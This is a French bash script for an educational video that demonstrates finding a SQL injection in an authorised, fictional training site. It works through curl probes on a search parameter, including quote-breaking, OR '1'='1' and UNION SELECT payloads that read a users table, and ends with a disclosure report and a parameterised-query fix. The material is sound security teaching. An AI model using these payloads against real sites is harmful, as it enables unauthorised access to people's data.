#!/usr/bin/env bash
# Vidéo 3 (version détaillée) : trouver une faille sur un site AUTORISÉ.
# Site de formation déployé sur Render, données entièrement fictives.
# Portée : uniquement le site cible ci-dessous. Lecture seule : aucune donnée n'est modifiée.
LESSON=02-faille-recherche-kali
. "$(dirname "$0")/lib.sh"
prepare_env
HOST="${TARGET:?TARGET doit être défini}"
U="https://$HOST"

# Préparation (non filmée) : fichier de comparaison, lisible par l'utilisateur kali.
cat > /home/kali/correction.py <<'PYEOF'
# Comparaison : version fragile et version corrigée
import sqlite3

# Base de test fictive, copie locale
db = sqlite3.connect(":memory:")
db.executescript("""
CREATE TABLE products (name, price);
INSERT INTO products VALUES ('Souris', 19);
CREATE TABLE users (username, role);
INSERT INTO users VALUES ('admin', 'admin');
INSERT INTO users VALUES ('alice', 'user');
""")

# Saisie piégée (la même que sur le site)
saisie = "Z%' UNION SELECT username, role FROM users --"

# Fragile : la saisie est collée dans la requête
base = "SELECT name, price FROM products WHERE name LIKE "
fragile = base + "'%" + saisie + "%'"

# Corrigée : le ? reçoit la saisie comme une donnée
corrigee = base + "?"

print("Fragile :", db.execute(fragile).fetchall())
print("Corrigée :", db.execute(corrigee, ("%" + saisie + "%",)).fetchall())
PYEOF
chown kali:kali /home/kali/correction.py

note "Étape 1 : qui je suis et où je suis"
run "whoami"
run "pwd"

note "Étape 2 : mettre à jour la liste des logiciels"
run "sudo apt update"

note "Étape 3 : installer curl"
run "sudo apt install -y curl"

note "Étape 4 : vérifier que curl est installé"
run "curl --version | head -n 1"

note "Étape 5 : demander au site s'il répond"
run "curl -sI $U/"

note "Étape 6 : trouver le formulaire de recherche"
run "curl -s $U/ | grep -o '<form[^>]*>'"

note "Étape 7 : voir l'adresse exacte envoyée par la recherche"
run "curl -s -G \"$U/search\" --data-urlencode \"q=Souris\" -o /dev/null -w '%{url_effective}\\n'"

note "Étape 8 : une recherche normale"
run "curl -s -G \"$U/search\" --data-urlencode \"q=Souris\" | grep -o '<li>[^<]*</li>'"

note "Étape 9 : une recherche sans résultat"
run "curl -s -G \"$U/search\" --data-urlencode \"q=Xyz\" | grep -o '<li>[^<]*</li>'"

note "Étape 10 : une apostrophe qui casse la requête"
run "curl -s -G \"$U/search\" --data-urlencode \"q=Souris'\" | grep -o 'Erreur SQL[^<]*'"

note "Étape 11 : deux apostrophes, pas d'erreur"
run "curl -s -G \"$U/search\" --data-urlencode \"q=Souris''\" | grep -o '<li>[^<]*</li>'"

note "Étape 12 : une condition toujours vraie"
run "curl -s -G \"$U/search\" --data-urlencode \"q=Z%' OR '1'='1' --\" | grep -o '<li>[^<]*</li>'"

note "Étape 13 : UNION avec un mauvais nombre de colonnes"
run "curl -s -G \"$U/search\" --data-urlencode \"q=Z%' UNION SELECT 'a' --\" | grep -o 'Erreur SQL[^<]*'"

note "Étape 14 : UNION avec deux colonnes"
run "curl -s -G \"$U/search\" --data-urlencode \"q=Z%' UNION SELECT 'a','b' --\" | grep -o '<li>[^<]*</li>'"

note "Étape 15 : un mauvais nom de table"
run "curl -s -G \"$U/search\" --data-urlencode \"q=Z%' UNION SELECT username, role FROM comptes --\" | grep -o 'Erreur SQL[^<]*'"

note "Étape 16 : lire la table users (sans les mots de passe)"
run "curl -s -G \"$U/search\" --data-urlencode \"q=Z%' UNION SELECT username, role FROM users --\" | grep -o '<li>[^<]*</li>'"

note "Étape 17 : préparer le dossier du signalement"
run "mkdir -p ~/signalement"
run "cd ~/signalement"
run "pwd"

note "Étape 18 : écrire le rapport, ligne par ligne"
run "echo \"RAPPORT DE SIGNALEMENT (site de formation)\" > rapport.txt"
run "echo \"Site : $HOST\" >> rapport.txt"
run "echo \"Page : /search, paramètre q\" >> rapport.txt"
run "echo \"Problème : injection SQL, la saisie est collée dans la requête\" >> rapport.txt"
run "echo \"Preuve : une apostrophe provoque une erreur SQL\" >> rapport.txt"
run "echo \"Impact : lecture des noms et rôles des comptes fictifs\" >> rapport.txt"
run "echo \"Correction : requête préparée, la saisie devient une donnée\" >> rapport.txt"
run "echo \"Vérification : la version corrigée ne renvoie rien\" >> rapport.txt"

note "Étape 19 : relire le rapport"
run "cat rapport.txt"

note "Étape 20 : installer python3"
run "sudo apt install -y python3"

note "Étape 21 : lire la version corrigée"
run "cat ~/correction.py"

note "Étape 22 : comparer les deux versions avec la même saisie"
run "python3 ~/correction.py"

note "Fin de la vidéo 3"
